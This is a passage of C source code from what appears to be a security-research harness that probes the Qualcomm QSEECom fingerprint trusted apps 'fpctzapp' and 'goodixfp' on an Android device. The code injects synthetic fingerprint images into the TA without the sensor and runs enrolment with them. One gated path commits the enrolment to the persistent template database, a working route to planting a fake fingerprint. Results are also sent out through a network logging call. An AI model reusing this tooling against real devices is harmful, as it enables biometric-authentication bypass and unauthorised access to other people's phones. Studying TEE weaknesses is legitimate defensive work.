                static const uint32_t decl[] = { 8, 0x28, 0x1000, 0x100000, 0xffffffffu };
                static const uint32_t sg[][2] = { {0xc,0}, {0x9,4}, {0x6,3}, {0xb,11} };
                for (size_t di = 0; di < sizeof(decl) / sizeof(decl[0]); di++)
                for (size_t si = 0; si < sizeof(sg) / sizeof(sg[0]); si++) {
                    memset(buf, 0, 0x1000);
                    put32(buf, 0, sg[si][0]); put32(buf, 4, sg[si][1]);
                    memset(base, 0, 0x80);
                    put32(base, 0, decl[di]);
                    struct qsee_ion_fd ifd[4];
                    memset(ifd, 0, sizeof(ifd));
                    ifd[0].fd = fdq.fd; ifd[0].off = 4;
                    errno = 0; send_alarmed = 0; alarm(8);
                    int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
                    alarm(0);
                    uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
                    snprintf(ln, sizeof(ln), "== fdecl d=%u g=%u s=%u rc=%d%s st=%08x ion=%08x rsp=%08x\n",
                             decl[di], sg[si][0], sg[si][1], rc, send_alarmed ? " ALARM" : "",
                             iw[2], iw[0], rw[0]);
                    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                }
            }
        }
        /* FPC hw-auth step 1 (from the HAL's fpc_tee_init_hw_auth): a
           separate fpctzapp session with a 0x400-byte buffer, plain
           QSEECom_send_cmd, packet (0x205,2), response at +0x40 up to
           0x3c0 bytes. */
        {
            struct QSEECom_handle *ha = NULL;
            int sr2 = QSEECom_start_app(&ha, "/firmware/image", "fpctzapp", 0x400);
            snprintf(ln, sizeof(ln), "== fhw start rc=%d\n", sr2);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (sr2 == 0 && ha) {
                uint8_t *b2 = *(uint8_t **)ha;
                uint32_t bl2 = *(uint32_t *)((char *)ha + 8);
                snprintf(ln, sizeof(ln), "== fhw buf=%p len=%u\n", (void *)b2, bl2);
                fprintf(o, "%s", ln); net_line(ln);
                if (b2 && bl2 >= 0x400) {
                    memset(b2, 0, 0x400);
                    put32(b2, 0, 0x205);
                    put32(b2, 4, 2);
                    errno = 0; send_alarmed = 0; alarm(8);
                    int rc = QSEECom_send_cmd(ha, b2, 0x40, b2 + 0x40, 0x3c0);
                    alarm(0);
                    uint32_t *rw = (uint32_t *)(b2 + 0x40);
                    snprintf(ln, sizeof(ln), "== fhw rc=%d%s st=%08x w=%08x %08x %08x\n",
                             rc, send_alarmed ? " ALARM" : "", rw[0], rw[1], rw[2], rw[3]);
                    fprintf(o, "%s", ln); net_line(ln);
                    for (int r = 0; r < 0x60; r += 16) {
                        int p2 = snprintf(ln, sizeof(ln), "== fhwr %02x:", r);
                        for (int j = 0; j < 16 && p2 < (int)sizeof(ln) - 4; j++)
                            p2 += snprintf(ln + p2, sizeof(ln) - p2, " %02x", b2[0x40 + r + j]);
                        snprintf(ln + p2, sizeof(ln) - p2, "\n");
                        fprintf(o, "%s", ln); net_line(ln);
                    }
                    fflush(o); fsync(2);
                }
                QSEECom_shutdown_app(&ha);
            }
        }
        /* Safe group/sub allowlist only (no blind group sweep: groups 0x2
           fs, 0x5/0xa sensor, 0x8 nav are stateful/destructive). 0x7f is an
           invalid-group negative oracle. */
        static const uint32_t safe[][2] = {
            {0xc, 0}, {0x9, 4}, {0x6, 3}, {0xb, 6}, {0xb, 8}, {0xb, 11},
            {0x3, 2}, {0x3, 4}, {0x7f, 0},
        };
        for (size_t si = 0; si < sizeof(safe) / sizeof(safe[0]); si++) {
            memset(buf, 0, 0x1000);
            put32(buf, 0, safe[si][0]); put32(buf, 4, safe[si][1]);
            memset(base, 0, 0x80);
            put32(base, 0, 0x1000);
            struct qsee_ion_fd ifd[4];
            memset(ifd, 0, sizeof(ifd));
            ifd[0].fd = fdq.fd; ifd[0].off = 4;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
            alarm(0);
            uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
            snprintf(ln, sizeof(ln), "== fsafe g=%u s=%u rc=%d%s st=%08x ion=%08x %08x %08x rsp=%08x\n",
                     safe[si][0], safe[si][1], rc, send_alarmed ? " ALARM" : "",
                     iw[2], iw[0], iw[1], iw[3], rw[0]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        /* 0xb safe subset only: 6 = unknown oracle, 8 = get_ids,
           11 = db id. begin/enrol/end/identify/qualify/update/delete/
           load_empty/set_active are blacklisted. */
        static const uint32_t safe_sub[] = {6, 8, 11};
        for (size_t sx = 0; sx < sizeof(safe_sub) / sizeof(safe_sub[0]); sx++) {
            uint32_t sub = safe_sub[sx];
            memset(buf, 0, 0x1000);
            put32(buf, 0, 0xb);
            put32(buf, 4, sub);
            memset(base, 0, 0x80);
            put32(base, 0, 0x1000);
            struct qsee_ion_fd ifd[4];
            memset(ifd, 0, sizeof(ifd));
            ifd[0].fd = fdq.fd; ifd[0].off = 4;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
            alarm(0);
            uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
            snprintf(ln, sizeof(ln), "== fsub cmd=0xb sub=%u rc=%d%s st=%08x ion=%08x %08x %08x %08x rsp=%08x\n",
                     sub, rc, send_alarmed ? " ALARM" : "",
                     iw[2], iw[0], iw[1], iw[2], iw[3], rw[0]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
    }
out:
    munmap(buf, 0x1000);
    close(fdq.fd);
    close(ion);
}

/* Sensor-free fpctzapp image injection (2026-12-03):
 *   (6,4) inject: pkt+0xc = size, pkt+0x10 = image; the TA requires
 *   exactly 0x2a00 bytes (56x192 8-bit raster) and copies them into the
 *   inline image object consumed by the bio algorithms.
 *   (6,1) retrieve_raw: size at +0xc, destination at +0x10; round-trip.
 *   (0xb,4) qualify: runs the image-quality parser on the injected
 *   buffer (no sensor, no DB write).
 * The HAL shares one TA handle for inject/capture/bio, so the injected
 * image is visible to qualify/enrol/identify. Gated by --fpc-inject. */
static void fpc_inject_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== finj ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== finj alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== finj map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== finj mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== finj start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    snprintf(ln, sizeof(ln), "== finj buf=%p len=%u\n", (void *)base, blen);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (!base || blen < 0x80) goto out;
    {
        /* Synthetic 56x192 8-bit image: checker blocks + gradient. */
        for (uint32_t i = 0; i < 0x2a00; i++) {
            uint32_t x = i % 56, y = i / 56;
            uint8_t c = (uint8_t)(((x / 4 + y / 4) & 1) ? 0x80 : 0x20);
            buf[0x10 + i] = (uint8_t)(c + (uint8_t)(y >> 3));
        }
        put32(buf, 0, 6); put32(buf, 4, 4); put32(buf, 8, 0);
        put32(buf, 0xc, 0x2a00);
        memset(base, 0, 0x80);
        put32(base, 0, 0x3000);
        struct qsee_ion_fd ifd[4];
        memset(ifd, 0, sizeof(ifd));
        ifd[0].fd = fdq.fd; ifd[0].off = 4;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
        alarm(0);
        uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
        snprintf(ln, sizeof(ln), "== finj rc=%d%s st=%08x rsp=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", iw[2], rw[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
    {
        /* (6,1) retrieve_raw round-trip: expect the injected bytes. */
        memset(buf, 0, 0x3000);
        put32(buf, 0, 6); put32(buf, 4, 1); put32(buf, 8, 0);
        put32(buf, 0xc, 0x2a00);
        memset(base, 0, 0x80);
        put32(base, 0, 0x3000);
        struct qsee_ion_fd ifd[4];
        memset(ifd, 0, sizeof(ifd));
        ifd[0].fd = fdq.fd; ifd[0].off = 4;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
        alarm(0);
        uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
        snprintf(ln, sizeof(ln), "== fretr rc=%d%s st=%08x rsp=%08x b10=%02x %02x %02x %02x\n",
                 rc, send_alarmed ? " ALARM" : "", iw[2], rw[0],
                 buf[0x10], buf[0x11], buf[0x12], buf[0x13]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
    {
        /* (0xb,4) qualify the injected image. */
        memset(buf, 0, 0x3000);
        put32(buf, 0, 0xb); put32(buf, 4, 4); put32(buf, 8, 0);
        memset(base, 0, 0x80);
        put32(base, 0, 0x3000);
        struct qsee_ion_fd ifd[4];
        memset(ifd, 0, sizeof(ifd));
        ifd[0].fd = fdq.fd; ifd[0].off = 4;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
        alarm(0);
        uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
        snprintf(ln, sizeof(ln), "== fqual rc=%d%s st=%08x rsp=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", iw[2], rw[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* Sensor-free enrolment step: begin_enrol (0xb,0) -> inject (6,4) ->
 * enrol (0xb,1). RAM-only; end_enrol (0xb,2) is NOT called (it writes
 * the wrapped template DB and is approval-gated). Gated by
 * --fpc-enrol. */
static void fpc_enrol_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fenr ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fenr alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fenr map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fenr mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== fenr start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    snprintf(ln, sizeof(ln), "== fenr buf=%p len=%u\n", (void *)base, blen);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (!base || blen < 0x80) goto out;
    {
        /* begin_enrol (0xb,0) */
        int rc = fpc_send1(h, base, buf, fdq.fd, 0xb, 0, 0);
        uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
        snprintf(ln, sizeof(ln), "== fenr begin rc=%d%s st=%08x rsp=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", iw[2], rw[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
    {
        /* inject (6,4): the same synthetic 56x192 raster */
        for (uint32_t i = 0; i < 0x2a00; i++) {
            uint32_t x = i % 56, y = i / 56;
            uint8_t c = (uint8_t)(((x / 4 + y / 4) & 1) ? 0x80 : 0x20);
            buf[0x10 + i] = (uint8_t)(c + (uint8_t)(y >> 3));
        }
        put32(buf, 0, 6); put32(buf, 4, 4); put32(buf, 8, 0);
        put32(buf, 0xc, 0x2a00);
        memset(base, 0, 0x80); put32(base, 0, 0x3000);
        struct qsee_ion_fd ifd[4];
        memset(ifd, 0, sizeof(ifd));
        ifd[0].fd = fdq.fd; ifd[0].off = 4;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
        alarm(0);
        uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
        snprintf(ln, sizeof(ln), "== fenr inject rc=%d%s st=%08x rsp=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", iw[2], rw[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
    {
        /* enrol (0xb,1): run the enrolment algorithm on the image */
        int rc = fpc_send1(h, base, buf, fdq.fd, 0xb, 1, 0);
        uint32_t *iw = (uint32_t *)buf, *rw = (uint32_t *)(base + 0x40);
        snprintf(ln, sizeof(ln), "== fenr enrol rc=%d%s st=%08x rsp=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", iw[2], rw[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* One fpctzapp modified-cmd exchange with an optional payload. */
static int fpc_send_pkt(struct QSEECom_handle *h, uint8_t *base, uint8_t *buf,
                        int ionfd, uint32_t group, uint32_t sub,
                        uint32_t size, const uint8_t *payload, uint32_t plen)
{
    memset(buf, 0, 0x3000);
    put32(buf, 0, group); put32(buf, 4, sub); put32(buf, 8, 0);
    put32(buf, 0xc, size);
    if (payload && plen) {
        if (plen > 0x2ff0) plen = 0x2ff0;
        memcpy(buf + 0x10, payload, plen);
    }
    memset(base, 0, 0x80);
    put32(base, 0, 0x3000);
    struct qsee_ion_fd ifd[4];
    memset(ifd, 0, sizeof(ifd));
    ifd[0].fd = ionfd; ifd[0].off = 4;
    errno = 0; send_alarmed = 0; alarm(8);
    int rc = QSEECom_send_modified_cmd(h, base, 0x40, base + 0x40, 0x40, ifd);
    alarm(0);
    return rc;
}

static void fpc_mk_raster(int kind, uint8_t *img)
{
    uint32_t x, y, i;
    for (i = 0; i < 0x2a00; i++) {
        x = i % 56; y = i / 56;
        switch (kind) {
        case 0: /* checker 4x4 */
            img[i] = (uint8_t)(((x / 4 + y / 4) & 1) ? 0x80 : 0x20);
            img[i] = (uint8_t)(img[i] + (uint8_t)(y >> 3));
            break;
        case 1: /* horizontal bars, period 8 */
            img[i] = (uint8_t)(((y / 4) & 1) ? 0xc8 : 0x3c);
            break;
        case 2: /* vertical bars, period 8 */
            img[i] = (uint8_t)(((x / 4) & 1) ? 0xc8 : 0x3c);
            break;
        case 3: /* diagonal bars */
            img[i] = (uint8_t)((((x + y) / 6) & 1) ? 0xc8 : 0x3c);
            break;
        case 4: /* vertical gradient */
            img[i] = (uint8_t)(0x20 + (y * 0xbf) / 191);
            break;
        case 5: { /* LCG noise */
            static uint32_t s = 0x1234567;
            s = s * 1103515245u + 12345u;
            img[i] = (uint8_t)(s >> 16);
            break;
        }
        case 6: img[i] = 0x00; break;
        case 7: img[i] = 0xff; break;
        case 8: /* triangle ridges ~period 14, horizontal */
            img[i] = (uint8_t)((y % 14) < 7 ? 0xd8 : 0x28);
            break;
        case 9: /* triangle ridges ~period 10, vertical, amplitude modulated */
            img[i] = (uint8_t)(((x % 10) < 5 ? 0xd0 : 0x30)
                               + (uint8_t)((y / 24) * 4));
            break;
        default: img[i] = 0x80; break;
        }
    }
}

/* Enrolment variants in one session: for each raster, a fresh TA
 * session: begin_enrol -> inject -> qualify -> enrol. RAM-only; no
 * end_enrol / DB write. Logs statuses for each variant. */
static void fpc_enrol_var_probe(FILE *o)
{
    static const char *names[] = {
        "checker", "hbar", "vbar", "diag", "grad", "noise",
        "zero", "ff", "ridgeH", "ridgeV",
    };
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fvar ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fvar alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fvar map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fvar mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    for (int v = 0; v < (int)(sizeof(names) / sizeof(names[0])); v++) {
        struct QSEECom_handle *h = NULL;
        int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
        if (sr != 0 || !h) {
            snprintf(ln, sizeof(ln), "== fvar %s start=%d\n", names[v], sr);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            continue;
        }
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        if (!base || blen < 0x80) {
            QSEECom_shutdown_app(&h);
            continue;
        }
        uint8_t img[0x2a00];
        fpc_mk_raster(v, img);
        int rb = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 0, 0, NULL, 0);
        uint32_t bst = ((uint32_t *)buf)[2];
        int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
        uint32_t ist = ((uint32_t *)buf)[2];
        int rq = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 4, 0, NULL, 0);
        uint32_t qst = ((uint32_t *)buf)[2];
        int re = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 1, 0, NULL, 0);
        uint32_t est = ((uint32_t *)buf)[2];
        snprintf(ln, sizeof(ln),
                 "== fvar %s begin=%d:%08x inj=%d:%08x qual=%d:%08x enrol=%d:%08x\n",
                 names[v], rb, bst, ri, ist, rq, qst, re, est);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        QSEECom_shutdown_app(&h);
        if (send_alarmed) {
            snprintf(ln, sizeof(ln), "== fvar %s ALARM, stopping\n", names[v]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            break;
        }
    }
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* Multi-touch enrolment: begin_enrol -> repeated inject/enrol with
 * different ridge orientations, reading the positive status and the
 * remaining-touches field at pkt[0xc]. RAM-only; no end_enrol. */
static void fpc_multitouch_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fmt ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fmt alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fmt map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fmt mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== fmt start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    {
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        if (!base || blen < 0x80) goto out;
        int rb = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 0, 0, NULL, 0);
        uint32_t bst = ((uint32_t *)buf)[2];
        snprintf(ln, sizeof(ln), "== fmt begin rc=%d st=%08x\n", rb, bst);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        for (int i = 0; i < 30; i++) {
            uint8_t img[0x2a00];
            fpc_mk_raster(1 + (i % 3), img); /* hbar/vbar/diag */
            int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
            uint32_t ist = ((uint32_t *)buf)[2];
            int re = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 1, 0, NULL, 0);
            uint32_t est = ((uint32_t *)buf)[2];
            uint32_t rem = ((uint32_t *)buf)[3];
            snprintf(ln, sizeof(ln),
                     "== ftouch %d inj=%d:%08x enrol=%d:%08x rem=%08x\n",
                     i, ri, ist, re, est, rem);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (send_alarmed) break;
            if (est == 0 || rem == 0) break;
        }
        {
            int r11 = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 11, 0, NULL, 0);
            uint32_t st = ((uint32_t *)buf)[2];
            snprintf(ln, sizeof(ln), "== fmt dbid rc=%d st=%08x id=%08x %08x\n",
                     r11, st, ((uint32_t *)buf)[4], ((uint32_t *)buf)[5]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            int r8 = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
            uint32_t st8 = ((uint32_t *)buf)[2];
            snprintf(ln, sizeof(ln), "== fmt count rc=%d st=%08x cnt=%08x\n",
                     r8, st8, ((uint32_t *)buf)[3]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* Full sensor-free enrolment: begin -> repeated inject/enrol until
 * remaining=0 -> end_enrol (0xb,2), then count/db id. end_enrol commits
 * the wrapped template DB (persistent in the TA storage); reversible
 * via delete/load_empty. Gated by --fpc-end. */
static void fpc_end_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fend ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fend alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fend map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fend mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== fend start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    {
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        if (!base || blen < 0x80) goto out;
        int rb = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 0, 0, NULL, 0);
        uint32_t bst = ((uint32_t *)buf)[2];
        snprintf(ln, sizeof(ln), "== fend begin rc=%d st=%08x\n", rb, bst);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        uint32_t rem = 0xffffffffu;
        int done = 0;
        for (int i = 0; i < 30; i++) {
            uint8_t img[0x2a00];
            fpc_mk_raster(1 + (i % 3), img);
            int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
            uint32_t ist = ((uint32_t *)buf)[2];
            int re = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 1, 0, NULL, 0);
            uint32_t est = ((uint32_t *)buf)[2];
            rem = ((uint32_t *)buf)[3];
            snprintf(ln, sizeof(ln), "== ftouch %d inj=%d:%08x enrol=%d:%08x rem=%08x\n",
                     i, ri, ist, re, est, rem);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (send_alarmed) break;
            if (rem == 0 || est == 0) { done = 1; break; }
        }
        if (done || rem == 0) {
            int rend = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 2, 0, NULL, 0);
            uint32_t est = ((uint32_t *)buf)[2];
            snprintf(ln, sizeof(ln), "== fend end_enrol rc=%d st=%08x\n", rend, est);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        } else {
            snprintf(ln, sizeof(ln), "== fend NOT complete rem=%08x, no end_enrol\n", rem);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        {
            int r8 = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
            uint32_t st8 = ((uint32_t *)buf)[2];
            snprintf(ln, sizeof(ln), "== fend count rc=%d st=%08x cnt=%08x id0=%08x\n",
                     r8, st8, ((uint32_t *)buf)[3], ((uint32_t *)buf)[4]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            int r11 = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 11, 0, NULL, 0);
            uint32_t st = ((uint32_t *)buf)[2];
            snprintf(ln, sizeof(ln), "== fend dbid rc=%d st=%08x id=%08x %08x\n",
                     r11, st, ((uint32_t *)buf)[4], ((uint32_t *)buf)[5]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* goodixfp safe probe: plain QSEECom send_cmd, req {cmd,p0,p1,p2},
 * response at rsp, in-band status byte at rsp+0x800. Read-only cmds:
 * 42 build, 18 status, 44 enroll count, 68 max enroll, 35 hw info,
 * 60 image-base status; 0x6f invalid oracle. Gated by --gx. */
static void gx_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "goodixfp", 0x2000);
    snprintf(ln, sizeof(ln), "== gx start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    snprintf(ln, sizeof(ln), "== gx buf=%p len=%u\n", (void *)base, blen);
